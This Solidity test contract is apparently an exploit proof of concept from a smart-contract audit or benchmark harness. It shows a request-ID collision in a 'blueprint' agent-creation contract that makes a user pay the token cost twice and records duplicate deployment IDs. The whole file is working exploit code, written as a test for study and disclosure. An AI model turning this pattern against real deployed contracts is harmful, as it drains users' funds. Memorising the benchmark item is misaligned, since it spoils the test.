// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant BASE64_PROPOSAL = "proposal";

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundUser(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createFirst(address user, string memory url) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            projectId, BASE64_PROPOSAL, address(0), url, address(mockToken)
        );
    }

    function _trySecond(address user, string memory url) private returns (bool ok) {
        vm.prank(user);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                projectId,
                BASE64_PROPOSAL,
                address(0),
                url,
                address(mockToken)
            )
        );
    }

    function exploit() internal override {
        address user = address(0xBEEF);
        address attacker = workerAddress;

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _configurePayment();
        _fundUser(user);

        uint256 balBefore = mockToken.balanceOf(user);

        bytes32 req1 = _createFirst(user, "url1");
        bool ok = _trySecond(user, "url2");
        assertTrue(ok, "second createAgentWithToken failed");

        bytes32 req2 = blueprint.getLatestDeploymentRequestID(user);
        assertEq(req1, req2, "requestID collision not observed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, req2);

        assertEq(mockToken.balanceOf(user), balBefore - 2 * COST, "user did not pay twice");

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projectId);
        assertEq(ids.length, 2, "duplicate deployment id not recorded");
        assertEq(ids[0], ids[1], "deployment ids differ");
    }
}
